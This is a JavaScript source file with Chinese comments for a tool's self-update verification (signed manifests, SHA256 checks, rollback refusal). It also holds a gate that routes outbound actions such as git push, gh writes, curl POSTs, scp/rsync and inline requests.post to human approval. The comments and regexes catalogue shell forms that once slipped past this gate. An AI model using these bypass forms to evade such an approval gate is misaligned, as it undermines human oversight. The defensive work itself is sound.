    if (norm(p.gitMarker) !== norm(ex.gitSha256)) reasons.push("随包 git(_tools/git)与本版本清单登记的不一致")
    if (norm(p.forgeMarker) !== norm(ex.forgeTree)) reasons.push("plugin-forge(market-corpus/plugin-forge)钉版与本版本清单登记的不一致")
  }
  return reasons
}

// 校验判定:缺校验值一律不许装(Windows 提示到发布页手动安装,Linux 版已暂停更新只告知暂停;不静默跳过校验)。
// wantSha(issue #7):上层已经决定了「这次以什么为准」(签名清单 > 资产 digest > 正文声明),
// 这里必须用那个值比对;自己再算一遍 expectedSha256(src) 会把清单依据丢掉,
// 变成「明明按清单放行了,却拿正文哈希验收」——清单与正文不一致时就会出岔子。
export function verifyUpdateIntegrity(src, actualSha, wantSha) {
  const want = String(wantSha || "").toLowerCase() || expectedSha256(src)
  const got = String(actualSha || "").toLowerCase()
  // 拒绝原因按平台出:Windows 引导到发布页手动下载 setup.exe 双击安装;别的平台(Linux 版已暂停更新)只告知暂停更新、不引导下载
  if (!want) return { ok: false, want, got, reason: process.platform === "win32"
    ? "更新包没有登记校验值(SHA256),为安全起见不自动安装:请到发布页手动下载 setup.exe 双击安装"
    : "更新包没有登记校验值(SHA256),为安全起见不自动安装;Linux 版已暂停更新,当前版本可以照常使用,无需下载或安装更新" }
  if (!/^[0-9a-f]{64}$/.test(got)) return { ok: false, want, got, reason: "更新包校验值算不出来(文件可能已被占用或损坏),已取消安装" }
  if (got !== want) return { ok: false, want, got, reason: "更新包校验不通过(SHA256 不一致,可能被供应商/镜像改包),已放弃此通道;期望 " + want.slice(0, 12) + "… 实算 " + got.slice(0, 12) + "…" }
  return { ok: true, want, got, reason: "" }
}

// ---------- 自更新的独立信任根(GitHub issue #12) ----------
// 只把 SHA256 写在 release 正文里,等于「哈希和包走同一条渠道」:渠道被劫持(token 泄露、
// 镜像被抢注)时两者可以一起换;而客户端原先在 GitHub/码云之间「取版本号最高的源」,
// 被劫持的一端只要谎报更高版本就能胜出。这里把信任根挪到随包内置的 ed25519 公钥:
// 发布端用私钥对「版本+资产名+体积+SHA256」清单签名,客户端验签通过才认这份哈希。
//
// 私钥只存在于发布机 %USERPROFILE%\.neko-workshop\(workbench/update_sign.cjs),仓库里没有;
// 私钥丢失 = 签不出新清单,那时自动更新会退到「双源必须互相印证」这条路,再不行就提示手动安装,
// 而不是悄悄装来路不明的包。
export const UPDATE_TRUST = {
  alg: "ed25519",
  // SPKI DER 的 base64;换钥匙时同步改这里并跑 test/update-integrity.test.ts
  pubkey: "MCowBQYDK2VwAyEAkNXfon/rHVzO59Ldq8O2ZH67W+bVu1/OeN2yVZpszzE=",
  manifestAsset: "N.E.K.O.PluginWorkshop-Manifest.json",
  // 码云发行版上带着分卷时,签名清单改用这个名字(内容与标准名的那份一字不差)。
  // v1.2.89 及以前的客户端会把 .partN 当候选,拿第一卷去核标准名的清单,核不上就判「清单不可信」—— 那是连 GitHub 通道
  // 一起拒掉的硬失败。它平时先核 GitHub 那份、验过就不再看码云这份,要到「GitHub 的清单取不到」时才会撞上;
  // 而那种网络下,正是码云该顶用的时候。老客户端不认这个新名字,有分卷的发行版上就不会出这件事;
  // 所以同一个码云发行版上,分卷与标准名的清单不能并存(发布脚本按这个规矩放,发布后核对脚本会查)
  volumeManifestAsset: "N.E.K.O.PluginWorkshop-Manifest-volumes.json",
  // 程序更新包(瘦身包,v1.2.94):精确名与 release_tls.SLIM_UPDATE_NAME 一致
  slimAsset: SLIM_UPDATE_NAME,
}

// 版本号比较:三段子数字,缺位补 0;与 studio 侧共用这一份实现(以前两处各写一遍会漂)
export function cmpVersion(a, b) {
  const pa = String(a || "").replace(/^v/i, "").split(/[.+-]/).map((x) => parseInt(x, 10) || 0)
  const pb = String(b || "").replace(/^v/i, "").split(/[.+-]/).map((x) => parseInt(x, 10) || 0)
  for (let i = 0; i < 3; i++) {
    const d = (pa[i] || 0) - (pb[i] || 0)
    if (d) return d > 0 ? 1 : -1
  }
  return 0
}

/**
 * 验清单签名并核对内容。doc 形如 { v, alg, payload(base64 的原始清单字节), sig(base64) }。
 * 验的是 payload 解码出来的**那段字节**,不做二次序列化(序列化风格一变就验不过)。
 *
 * expect(issue #3):必须核对清单说的是不是「这次真要装的那一版」——
 * 一张签名完全合法的**旧版清单**如果也被接受,就等于允许拿旧签名骗回滚。
 * @param {{version?:string, asset?:string, size?:number}} [expect] 本次更新目标的版本/资产名/体积
 * @param {string} [pubkeyB64] 覆盖公钥(仅测试用:示范素材用独立测试密钥签,不碰生产私钥)
 * @returns {{ok:boolean, fatal:boolean, manifest:?object, reason:string}}
 *   fatal=true 表示「签名有问题或内容与目标不符」,调用方必须直接拒装,
 *   不能退化成「没有清单」再靠双渠道互证放行(issue #3 指出的正是这条降级路径)。
 */
export function verifyUpdateManifest(doc, expect, pubkeyB64) {
  // code 只给调用方要区分的那一种失败(体积对不上,见 manifestMismatch);其余失败都是「清单本身不可信」,不用区分
  const bad = (reason, fatal, code = "") => ({ ok: false, fatal: !!fatal, manifest: null, reason, code })
  if (!doc || typeof doc !== "object") return bad("清单不是一个对象", true)
  if (doc.alg !== UPDATE_TRUST.alg) return bad("签名算法不认识:" + doc.alg, true)
  if (!doc.payload || !doc.sig) return bad("清单缺 payload 或 sig", true)
  let payload
  let sig
  try {
    payload = Buffer.from(String(doc.payload), "base64")
    sig = Buffer.from(String(doc.sig), "base64")
  } catch {
    return bad("清单的 base64 解不开", true)
  }
  let m
  try { m = JSON.parse(payload.toString("utf8")) } catch { return bad("清单正文不是 JSON", true) }
  let ok = false
  try {
    const { createPublicKey, verify } = require("node:crypto")
    const pub = createPublicKey({
      key: Buffer.from(String(pubkeyB64 || UPDATE_TRUST.pubkey), "base64"), format: "der", type: "spki",
    })
    ok = verify(null, payload, pub, sig)
  } catch (e) {
    return bad("验签不可用:" + (e && e.message ? e.message : e), true)
  }
  if (!ok) return bad("清单签名不匹配(公钥对不上,或清单被改过)", true)
  const sha = String(m.sha256 || "").toLowerCase()
  if (!/^[0-9a-f]{64}$/.test(sha)) return bad("清单里没有合法的 SHA256", true)
  if (!(Number(m.size) > 0)) return bad("清单体积不合法", true)
  // 内容必须对应本次目标(旧清单/别的资产一概不算数)
  const e = expect || {}
  const norm = (v) => String(v || "").replace(/^v/i, "")
  if (e.version && norm(m.version) !== norm(e.version)) {
    return bad("清单版本(v" + norm(m.version) + ")与要装的版本(v" + norm(e.version) + ")不一致——可能是旧清单被拿来骗回滚", true)
  }
  // v1.2.94:程序更新包(slim)轨道。顶层字段仍是 Setup.exe 的那一份,老客户端只读顶层、忽略多出的 slim 键;
  // 请求 slim 时核可选的 slim 声明,并把 slim 的 size/sha256 提升为返回 manifest 的顶层字段(调用方据此设 trustSize/download).
  if (String(e.asset || "") === SLIM_UPDATE_NAME) {
    const s = m.slim
    if (!s || typeof s !== "object" || Array.isArray(s)) {
      // 清单里没有 slim 声明(旧清单重签遗漏、误传资产、发布半途中断):只算这条 slim 轨道不可用,fatal=false,
      // 调用方回退同一张签名清单顶层的完整包,不能把整个更新拒掉
      return bad("清单里没有程序更新包的声明(slim),这条更新源用不了瘦身包", false, "slim-unavailable")
    }
    if (String(s.asset || "") !== SLIM_UPDATE_NAME) {
      return bad("清单里的 slim 资产名(" + s.asset + ")与本次要下载的资产(" + SLIM_UPDATE_NAME + ")对不上", false, "slim-unavailable")
    }
    const ssha = String(s.sha256 || "").toLowerCase()
    if (!/^[0-9a-f]{64}$/.test(ssha)) return bad("清单里的 slim.sha256 不合法", true)
    if (!Number.isInteger(s.size) || s.size <= 0) return bad("清单里的 slim.size 不合法", true)
    const ex = s.extras
    if (!ex || typeof ex !== "object" || Array.isArray(ex)) {
      return bad("清单里的 slim.extras 缺失(客户端要据此判断本机运行环境能否走瘦身包)", true)
    }
    const extras = {}
    for (const k of ["forgeTree", "gitSha256", "engineSha256"]) {
      const v = String(ex[k] || "").toLowerCase()
      if (!/^[0-9a-f]{64}$/.test(v)) return bad("清单里的 slim.extras." + k + " 不是 64 位十六进制", true)
      extras[k] = v
    }
    if (e.size && Number(s.size) !== Number(e.size)) {
      return bad("清单体积(" + s.size + ")与渠道声明(" + e.size + ")对不上", true, "size")
    }
    return {
      ok: true, fatal: false, reason: "",
      manifest: {
        ...m,
        asset: SLIM_UPDATE_NAME,
        size: Number(s.size),
        sha256: ssha,
        extras,
        track: "slim",
        slim: { asset: SLIM_UPDATE_NAME, size: Number(s.size), sha256: ssha, extras },
      },
    }
  }
  if (e.asset && String(m.asset || "") !== String(e.asset)) {
    return bad("清单里的资产名(" + m.asset + ")与本次要下载的资产(" + e.asset + ")对不上", true)
  }
  if (e.size && Number(m.size) !== Number(e.size)) {
    return bad("清单体积(" + m.size + ")与渠道声明(" + e.size + ")对不上", true, "size")
  }
  return { ok: true, fatal: false, manifest: { ...m, sha256: sha }, reason: "" }
}

/**
 * 选定要更新的版本,并判断这个结论有多少独立性(issue #12 第 2 点、#12/#3 组合)。
 * @param sources    渠道列表 [{source,version,notes,assets}]
 * @param manifest   清单结论:{sha, fatal, reason}(没有清单就传 {});也兼容直接传 sha 字符串
 * 规则(按信任强度从高到低):
 *   - 清单签名有问题或与目标不符(fatal)→ **直接拒装**,不退化成「靠双渠道互证」放行(issue #3);
 *   - 各渠道对同一版本声明的哈希互相矛盾 → 拒装;
 *   - 该版本被 ≥2 个渠道同时报出 → 渠道互相印证,可以装(trustRoot="agreement");
 *   - 只有 1 个渠道报这个版本 → 必须有验签通过的清单(trustRoot="manifest"),否则拒装。
 */
export function planUpdateTarget(sources, manifest) {
  const mf = typeof manifest === "string" ? { sha: manifest } : (manifest || {})
  if (mf.fatal) {
    return { ok: false, version: String(mf.version || ""), trustRoot: "manifest", reason: "更新清单不可信:" + (mf.reason || "验签未通过") + "(不因「多渠道一致」而放行)" }
  }
  const signed = String(mf.sha || "").toLowerCase()
  const list = (sources || []).filter((s) => s && s.version)
  if (!list.length) return { ok: false, version: "", trustRoot: "", reason: "一个版本信息都没拿到" }
  const best = list.map((s) => s.version).sort((a, b) => cmpVersion(b, a))[0]
  const agree = list.filter((s) => cmpVersion(s.version, best) === 0)
  const declared = [...new Set(agree.map((s) => expectedSha256(s)).filter(Boolean).map((x) => x.toLowerCase()))]
  if (signed && declared.length && declared[0] !== signed) {
    return { ok: false, version: best, trustRoot: "manifest", reason: "签名清单与渠道正文声明的 SHA256 不一致(" + declared[0].slice(0, 10) + "… vs " + signed.slice(0, 10) + "…),拒装" }
  }
  if (declared.length > 1) {
    return { ok: false, version: best, trustRoot: "", reason: "多个渠道对 v" + best + " 声明的 SHA256 不一致(" + declared.map((x) => x.slice(0, 10) + "…").join(" / ") + "),拒装并提示手动下载" }
  }
  if (agree.length < 2 && !signed) {
    return { ok: false, version: best, trustRoot: "", reason: "只有 " + agree.map((s) => s.source).join("/") + " 一个渠道报 v" + best + ",又没有可用的签名清单印证——单渠道被劫持就能推着升级,所以不自动装" }
  }
  return {
    ok: true,
    version: best,
    channels: agree.map((s) => s.source),
    sha: signed || declared[0] || "",
    trustRoot: signed ? "manifest" : "agreement",
    reason: "",
  }
}

// ---------- 外发写操作门禁(GitHub issue #9) ----------
// 无人值守跑到「推送到远端 / 建 issue / 开 PR / 往外部接口 POST」这一步时,不能由程序替用户点头:
// 这类动作把内容和仓库权限交到外面,事后撤不回(公开出去的 issue 删了也有缓存/邮件)。
// 工坊的默认姿态:命中特征就把决定权交回界面等真人点;拿不到真人应答一律按拒绝处理。
// 只读命令(git status/log/diff、gh issue view/list、拉取)不在此列,照常放行。
// 只读动词:这些子命令不改仓库外内容,照常放行(gh 的 list/view/diff/status 与 git 的本地操作)
const GH_READ_VERBS = ["list", "view", "status", "diff", "checkout", "watch", "log", "search", "get", "counts"]
const GH_WRITE_SCOPES = ["issue", "pr", "release", "repo", "workflow", "run", "actions", "gist"]
// git/gh 的全局选项(带值或不带值),必须跳过才能看到真正的子命令——否则 `git -C repo push`、
// `gh --repo x issue create` 这种写法会绕过判定(issue #10 指名)
const GIT_GLOBAL_VALUED = ["-C", "-c", "--git-dir", "--work-tree", "--namespace", "--exec-path", "--super-prefix"]
const GIT_GLOBAL_BARE = ["--no-pager", "--literal-pathspecs", "--no-optional-locks", "--bare", "--paginate", "-m", "-v", "-q"]
const GH_GLOBAL_VALUED = ["-R", "--repo", "--hostname", "--json", "--jq", "--template"]
// HTTP 写请求的形态(issue #10 复核第二轮:之前只认 --data/--json/-F,`curl https://hook -d '{...}'` 这种不带 -X 的写法
// 被判成「非外发」自动放行)。issue #26 起拆成三支,由 httpWriteEvidence 合起来判:
//   - 短选项 -d / -F / -T 单独一条区分大小写的规则:以前整条带 /i,`curl -f <地址>`、`curl -D h.txt <地址>` 这种只读 GET
//     也被 -F / -d 命中。值可以直接粘在后面(-dk=1、-Ff=@a、-Ta),也可以和别的无参短选项合写(-sd、-sSd);
//   - 长选项与 PowerShell 的 -Method / -Body 不分大小写、动词可带引号;补上 --request、wget 的 --body-data / --body-file,
//     工具名单补上 irm(Invoke-RestMethod 的别名);
//   - 指定方法的选项后面只放行只读动词,清单外的 LOCK、MKCOL 这类一律按写请求。
const HTTP_TOOL_RE = /\b(curl|wget|Invoke-RestMethod|Invoke-WebRequest|iwr|irm)\b/i
const HTTP_READ_VERB_RE = /^(?:get|head|options|default)$/i
// 短选项:-d / -F / -T 必须是词里最后一个字母(它后面跟的是值)。前面允许合写别的无参短选项
// (字符类里那串字母:curl 的 -a、-f、-i、-k、-s、-S、-L、-O 这些);-u、-o、-H、-A 自己带值,不在其中,
// 所以 `-uadmin`、`-oFile.txt` 这种「带值选项粘着值」的写法不会被读成写请求
const HTTP_SHORT_WRITE_RE = /(?:^|[\s"'(={,$])-(?:[a0-6fGghijJklLMnNOpqRsSvVZ#])*[dFT]/
const HTTP_LONG_WRITE_RE = /--data\b|--data-raw\b|--data-binary\b|--json\b|--form\b|--form-string\b|--upload-file\b|--post-data\b|--post-file\b|--content-post\b|--body-data\b|--body-file\b|-Bo(?:dy)?\b|-Form\b/i
// 指定方法的选项:curl 的 -X / --request、wget 的 --method、PowerShell 的 -Method(参数名可以缩写到 -Me)。
// 第二个捕获组是后面的动词:没有动词、或动词不在只读清单里,都按写请求
const HTTP_METHOD_RE = /(?:^|[\s"'(={,$])(-[A-Za-z]*X|--request|--method|-Method(?![-\w])|-Me(?:t(?:h(?:o)?)?)?(?![-\w]))["']?[=\s:]*["']?([A-Za-z]*)/g
// 小写的 -x 是 curl 的代理选项,不是方法。改之前整条正则不分大小写,`-x POST` 也判外发;这一条照旧留着,不放松
const HTTP_LOWER_X_RE = /-x\s*['"]?(POST|PUT|PATCH|DELETE)/i
// 注意:正则里的斜杠必须转义,否则字面量被 // 提前截断(踩过)
const REMOTE_URL_RE = /https?:\/\/[^/"'\s]+/i
const OUTWARD_TEXT_VERB = /(推送|推上|推给|推到|发到|发布到|上传到|传到|同步到|提交\s*(一个|这个)?\s*(issue|工单)|新建\s*(一个|这个)?\s*(issue|工单|PR)|创建\s*(一个|这个)?\s*(issue|工单|PR|合并请求)|开\s*(一个|这个)?\s*(PR|issue|工单|合并请求)|合并\s*(PR|合并请求)|提\s*(一个)?\s*issue|publish)/i
const OUTWARD_TEXT_TARGET = /(github|gitee|码云|远端|远程仓库|仓库|线上|公开|issue|工单|\bPR\b|合并请求|release|registry|npm|镜像仓库|插件市场|marketplace)/i
// 解释器内联代码走网络:python -c "requests.post(...)" / node -e "fetch(...)" 这类
// 用命令正则永远列不全,所以这里按「解释器 + 内联代码开关 + 远端 URL/写方法」三件同时命中才算
// (py 是 Windows 上的 Python 启动器,py -c 与 python -c 是同一回事;issue #26 补上)
const INLINE_INTERP_RE = /(?:\bpython[0-9.]*\b|\bpy\b|\bnode\b|\bbun\b|\bdeno\b|\bpwsh\b|\bpowershell\b|\bphp\b|\bperl\b|\bruby\b|\bbash\b|\bsh\b)(?=[\s\S]{0,40}(?:\s-c\s|\s-e\s|--command\s|--eval\s|--input-string\s|-EncodedCommand\s))/i
const REMOTE_CALL_CODE_RE = /(requests\.(post|put|patch|delete)|httpx\.(post|put|patch|delete)|urllib\.request|urlopen|http\.client|aiohttp|fetch\s*\(|axios|invoke-restmethod|invoke-webrequest|newman|webhook)/i
// 其它「把东西送到机器外面」的通道(issue #1 补充):对象存储、镜像仓库、包索引、远端复制
const OTHER_OUTWARD_RE = [
  [/\b(twine|cargo|gem)\s+(upload|publish|push)\b/i, "发布包到远端索引"],
  [/\b(mvn|gradle)\s+(deploy|publish)\b/i, "发布构件到远端仓库"],
  [/\b(docker|podman|nerdctl|buildah)\s+push\b/i, "推送镜像到远端仓库"],
  [/\bscp\b|\bsftp\b|\bftp\b\s+-/i, "往远端主机传文件"],
  // rsync 的远端形态:host:/path、user@host:/path、::模块。
  // 冒号前要求至少两个字符,免得把 Windows 盘符(C:/)当远端 —— 本地复制不该弹窗
  [/\brsync\b[^\n]*?(?:::|[A-Za-z][\w.-]+:\/|[A-Za-z][\w.-]*@[\w.-]+:\/)/i, "rsync 到远端主机"],
  [/\b(aws|aliyun|ossutil|gsutil|az|b2)\b[^\n]{0,60}\b(cp|sync|upload|deploy)\b/i, "上传到对象存储"],
  [/\bhelm\s+push\b|\bargo\s+push\b/i, "推送到远端 chart/仓库"],
  // 「脚本内部再外发」:名字暗示 deploy/publish/release/upload/ship/push 的脚本按外发对待(issue #1 第 1 条点名 python deploy.py)。
  // 这是启发式兜底,不假装穷尽:叫 build_all.py 里塞 requests.post 仍然只能靠 W1 人工确认;
  // 反面也要守住——日常工具脚本(static_check.py、check-page.mjs)不许弹窗,否则门禁会把人问死。
  [/\b(?:python|py|node|bun|deno|bash|sh|zsh|pwsh|powershell)\b[^\n]{0,120}?\b[\w./\\-]*(?:deploy|publish|release|upload|ship|push)[\w.-]*\.(?:py|sh|bash|js|mjs|cjs|ps1)\b/i, "运行名字暗示要外发的脚本"],
]
// 别名/配置类「绕道推送」:git -c alias.x=push、git config alias.push 'push --mirror'
const GIT_ALIAS_RE = /\bgit\b[^\n]{0,80}\balias[.=][^\n]{0,40}\bpush\b/i
// 复合命令分段符:引擎的 glob 不跨空格,`git add . && git push` 要拆开逐段判定(issue #1)
// 单个 `&`(后台/并列,如 `git status & git push`)同样是分隔符——以前只拆 &&/||/;/|/换行,
// 于是 `git status & git push origin main` 整段被判成非外发并自动回 once(issue #10 复核第二轮)。
const SEGMENT_SPLIT = /(?:&&|\|\||[;\n|&])/
// 但重定向里的 & 不是分隔符:`2>&1`、`>&2` 遮掉后再拆,免得把日常命令读成外发。
// issue #26 收紧成只遮「确实是一个运算符」的写法(cmd 与 PowerShell 5.1 拿 echo 命令实试过;本机没有 bash,
// 涉及 bash 的说法是按它的语法写的,没有实跑):
//   - `>` 与 `&` 必须挨着:中间隔空格(`2> &1`)在 cmd 与 PowerShell 里都是语法错误,遮掉它没有意义;
//   - 前后不吃换行:以前 `\s*` 能跨行,`git status 2` 换行 `>&2 git push` 被并成一段,首个子命令是 status 就整条放行
//     (cmd 里第二行 `>&2 <命令>` 照样执行那个命令:实测 `echo a 2` 换行 `>&2 echo b`,两行都执行了);
//   - `&>` 不再整段遮掉。在 bash / PowerShell 7 里它是一个重定向运算符,但在 cmd 里就是分隔符加 `>nul`:
//     `echo a &>nul echo b` 只打印 a。遮掉它等于吃掉分隔符,`git status &>nul git push` 照样是绕过。
//     拆开以后多出来的那一段是 `> /dev/null` 这种,不含外发形态,`echo a &> /dev/null` 不会被误判。
const REDIRECT_RE = /(?:\d|\*)*[ \t]*>+&[ \t]*\d*/g
function splitCommandSegments(s) {
  // 遮掉重定向再拆;段文本本身少了 `2>&1` 之类不影响判定(那些不是外发形态)
  return String(s || "").replace(REDIRECT_RE, " ").split(SEGMENT_SPLIT)
}
// 续行(issue #26):行尾的 `^`(cmd)、`\`(bash)、反引号(PowerShell)接换行,把程序名和子命令拆在两行
// (`git ^` 换行 `push`),按行拆段以后哪一行都不像推送。shell 执行前会把续行符连同换行一起去掉,这里照做
function joinContinuations(s) {
  return String(s || "").replace(/\^\r?\n/g, "").replace(/[\\]\r?\n/g, "").replace(/`\r?\n/g, "")
}

// 命令替换体提取(issue #26):`$(git push)`、`git push` 反引号包裹的内层是会被 shell 真执行的命令,
// 拆段逻辑看不见 $() 内部;以前取子命令时 `push)` 连右括号一起被取走,真实推送被当成普通文本放行
// (实测 `echo $(git push)` 被自动回 once)。这里把每个替换体单独拎出来按整命令判,判不出再逐段判;
// 嵌套 $() 至少能解出最内层,拦推送形态够用。
function commandSubstitutionBodies(s) {
  const out = []
  const re = /\$\(([^()]*)\)|`([^`]*)`/g
  let m
  while ((m = re.exec(String(s || "")))) out.push(String(m[1] != null ? m[1] : m[2] || ""))
  return out.filter(Boolean)
}
// 「括号/编号包裹」的文本形态(issue #26 报告的 `#26 (git push)`):多数是 commit 消息/注释,不执行;
// 但判定上宁可多问一次,也不让「把 git push 包一层就溜过去」成为可依赖的绕法。
const WRAPPED_PUSH_RE = /\(\s*git\s+(?:push|send-email)\b[^()]{0,60}\)/i

// 词的清洗:去掉两侧引号 → 在 < > 处截断(push>out.log → push)→ 去掉首尾括号(push) → push)
function cleanToken(t) {
  return String(t || "").replace(/^["']|["']$/g, "").replace(/[<>].*$/, "").replace(/^[({]+/, "").replace(/[)}]+$/, "")
}
// gh 的动词用同一个清洗,但不去引号:`gh pr "list"` 以前按「不是只读动词」判外发,这里不放松
function cleanVerb(t) {
  return String(t || "").replace(/[<>].*$/, "").replace(/^\(+/, "").replace(/[)}]+$/, "")
}
// 子命令是变量或间接取值(而且必须跟程序名之间隔着空白,见 parseAfter 的 glued):
// cmd 的 %X% / !X!、bash 与 PowerShell 的 $x / ${x} / $args、PowerShell 的 @args、命令替换 $(…) 或反引号
const INDIRECT_TOKEN_RE = /^[$%!@`]/
// git 认子命令的唯一前缀缩写:pus 只对应 push,send… 只对应 send-email
const SEND_EMAIL_PREFIX_RE = /^send(?:-e(?:m(?:a(?:i(?:l)?)?)?)?)?$/i

// 找程序名、取子命令,返回 [{ 子命令, 之后剩余部分, glued }, …](没出现程序名时是空数组)
// issue #26:同一个根因(子命令取错)下留着好几条绕过,取错就判成非外发、自动放行,这里一并取准:
//   - 程序名允许带 .exe 后缀、后面紧跟收尾引号(git.exe push、"C:\Program Files\Git\cmd\git.exe" push、"git" push、
//     & "git" push),剩余部分按匹配到的整段长度来切——以前 \bgit\b 命中的是 git.exe 里的 git,切出来的是 .exe;
//     「"git" push」则因为 git 后面紧跟收尾引号,一个词都取不到;
//   - 重定向不是子命令:2>&1 这类先遮掉,其余的 >、>>、< 连同目标整个跳过(git 2>nul push、git > out.log push);
//   - 子命令先在 < > 处截断(git push>out.log、git push>>out.log),再去掉首尾括号((git push) 取到的是 push));
//     引号里是空的词、单独成词的转义或续行符(^、\、反引号)跳过;
//   - 比较子命令时不分大小写(Windows 的 cmd 不分大小写,git PUSH 照样是 push),git 认的子命令前缀缩写也算。
// 程序名有两种找法:严的只认「前后是开头、空白、引号、分隔符、重定向符」的那个(带路径时
// `…\Program Files\Git\cmd\git.exe` 里的目录名 Git 不算);松的是以前的 \bgit\b。严的找到的就按它切;
// 松的找到而严的没找到(--git-dir=x push、x.git push 这种拿不准是不是 git 的写法)照旧按松的判;
// 两种找法位置不一样时两个都判。只加不减:以前认得出是推送的,现在照样认得出。
// 拿不准的不在这里猜:子命令是个变量或间接取值时照原样返回,由 gitGhWhy 判成「应询问」。
function subcommandCandidates(s, bin, valued, bare) {
  const found = []
  // 严的:捕获组 1 是名字前面的那个字符,2 是开头的引号,3 是程序名
  const strict = new RegExp("(^|[^\\w.-])([\"']?)(" + bin + ")(?:\\.exe)?[\"']?(?=$|[\\s\"'<>;&|)])", "i").exec(s)
  const loose = new RegExp("\\b(" + bin + ")\\b(?:\\.exe)?[\"']?", "i").exec(s)
  for (const [m, lead] of [[strict, strict ? strict[1].length + strict[2].length : 0], [loose, 0]]) {
    if (!m) continue
    const nameAt = m.index + lead
    if (found.some((f) => f.nameAt === nameAt)) continue
    found.push({ nameAt, end: m.index + m[0].length })
  }
  return found.map((f) => parseAfter(s, f.end, valued, bare))
}

// 从程序名(连同 .exe 与收尾引号)之后逐 token 扫,跳过全局选项,取到子命令为止。
// glued=true 表示取到的子命令跟程序名之间没有空白(ssh -T git@github.com 里的 @github.com、
// 文档里的 `.git` 后面紧跟反引号):那不是 git 的子命令,只当普通文本判
function parseAfter(s, from, valued, bare) {
  // 2>&1 这类重定向先遮掉
  const rest = s.slice(from).replace(REDIRECT_RE, " ")
  const toks = rest.match(/^\s*((?:(?:-\S+|"[^"]*"|'[^']*'|[^\s"']+)\s*)*)/)
  const list = (toks ? toks[1] : "").trim().split(/\s+/).filter(Boolean)
  // 重定向连同它的目标整个去掉:>out.log 的目标是粘着的,> out.log 的目标在下一个词
  const items = []
  for (let i = 0; i < list.length; i++) {
    const t = list[i]
    if (!/^["']/.test(t) && /^(?:\d*\*?)?[<>]/.test(t)) {
      if (!t.replace(/^[\d*]*[<>]+&?/, "")) i++
      continue
    }
    items.push(t)
  }
  const glued = !/^\s/.test(rest)
  for (let i = 0; i < items.length; i++) {
    const t = items[i]
    if (/^--[^=]+=/.test(t)) {
      const k = t.split("=")[0]
      if (valued.includes(k)) continue
      if (bare.includes(k) || /^-/.test(k)) continue
      return { sub: t, rest: items.slice(i + 1).join(" "), glued } // --git-dir=x 形式:等号后不是子命令
    }
    if (/^-/.test(t)) {
      if (valued.includes(t)) { i++; continue }   // -C <值>
      if (bare.includes(t)) continue
      // 未知选项:后面还可能是子命令,继续扫但不能越过它猜
      continue
    }
    const sub = cleanToken(t)
    // 跳过两种不是词的东西:只有一个引号的词(如 "git" 后面紧跟的那个收尾引号被取成空词);
    // 单独成词的转义/续行符(^、\、反引号),例如 `git ` 换行 `push` 里 git 后面紧跟的那个行尾反引号
    if (!sub || /^[`\\^]$/.test(sub)) continue
    return { sub, rest: items.slice(i + 1).join(" "), glued }
  }
  return { sub: "", rest: "", glued }
}

// git / gh 两条判定,单独成函数:cmd 的 ^ 转义、PowerShell 的反引号转义去掉之后还要再判一遍(见 outwardEvidence)
function gitGhWhy(s) {
  for (const g of subcommandCandidates(s, "git", GIT_GLOBAL_VALUED, GIT_GLOBAL_BARE)) {
    if (!g.sub) continue
    const sub = String(g.sub).toLowerCase()
    if (sub === "push" || sub === "pus") return "git push(推送到远端仓库)"
    if (SEND_EMAIL_PREFIX_RE.test(sub)) return "git send-email(往外发邮件)"
    if (sub === "lfs" && /^\s*push\b/i.test(g.rest)) return "git lfs push(推送到远端仓库)"
    if (!g.glued && INDIRECT_TOKEN_RE.test(String(g.sub))) return "git 的子命令是变量或间接取值(" + g.sub + "),执行前看不出是不是推送"
  }
  for (const h of subcommandCandidates(s, "gh", GH_GLOBAL_VALUED, [])) {
    if (!h.sub) continue
    const scope = String(h.sub).toLowerCase()
    const verb = cleanVerb(String(h.rest || "").split(/\s+/)[0])
    if (scope === "api") return "gh api(可直接调远端写接口)"
    if (!h.glued && INDIRECT_TOKEN_RE.test(String(h.sub))) return "gh 的子命令是变量或间接取值(" + h.sub + "),执行前看不出是不是写操作"
    if (GH_WRITE_SCOPES.includes(scope) && !GH_READ_VERBS.includes(String(verb).toLowerCase())) {
      return "gh " + scope + " " + verb + "(改远端仓库内容)"
    }
  }
  return ""
}

// 逐段判(不含 HTTP 写:那一条在整条命令上按调用分组判,见 httpWriteOutward)
function segmentsWhy(text) {
  for (const seg of splitCommandSegments(text)) {
    const why = outwardEvidenceOne(String(seg || "").trim(), true)
    if (why) return why
  }
  return ""
}

// ---------- HTTP 写请求:形态、本机豁免、按「一次调用」分组 ----------
// 一次调用里有没有写请求的形态(空串=没有)。只认形态,目标是不是本机另见 allAddressesLocal
function httpWriteEvidence(s) {
  const t = String(s || "")
  // 短选项只对 curl 认:它的 -d / -F / -T 是单个字母。wget 没有这样的短选项;PowerShell 的参数是整词,
  // -Method、-OutFile 的词尾同样是 d / F / T,套同一条规则会把下载网页也读成写请求
  if (/\bcurl(?:\.exe)?\b/i.test(t) && HTTP_SHORT_WRITE_RE.test(t)) return "curl 的短选项 -d / -F / -T"
  if (HTTP_LONG_WRITE_RE.test(t)) return "带数据的长选项或 -Body"
  for (const m of t.matchAll(HTTP_METHOD_RE)) {
    if (!HTTP_READ_VERB_RE.test(m[2])) return "方法 " + (m[2] || "(缺)") + "(" + m[1] + ")"
  }
  if (HTTP_LOWER_X_RE.test(t)) return "方法(小写 -x 后面跟着写动词)"
  return ""
}

// 一个主机是不是本机。schemed=true 表示它取自带 scheme、前面没有 user@ 的 URL。
// 内网段(10. / 192.168. / 172.16–31.)只在那种 URL 里算本机——改之前就是这样判的,这里不放宽
function isLocalHost(host, schemed) {
  const raw = String(host || "").toLowerCase()
  const v6 = /^\[([0-9a-f:]+)\](?::\d+)?$/.exec(raw)
  if (v6) return v6[1] === "::1"
  if (/^0(?::0){7}:1(?::\d+)?$/.test(raw)) return true
  if (/^\[/.test(raw)) return false
  // 端口在第一个冒号后面(PowerShell 的 `http://127.0.0.1:$port` 冒号后面不一定是数字)
  const h = raw.includes(":") ? raw.slice(0, raw.indexOf(":")) : raw
  if (h === "localhost" || h.endsWith(".localhost")) return true
  const m = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/.exec(h)
  if (!m) return false
  const ip = m.slice(1).map(Number)
  if (ip.some((x) => x > 255)) return false
  if (ip[0] === 127 && ip[1] === 0 && ip[2] === 0 && ip[3] === 1) return true
  return !!schemed && (ip[0] === 10 || (ip[0] === 192 && ip[1] === 168) || (ip[0] === 172 && ip[1] >= 16 && ip[1] <= 31))
}
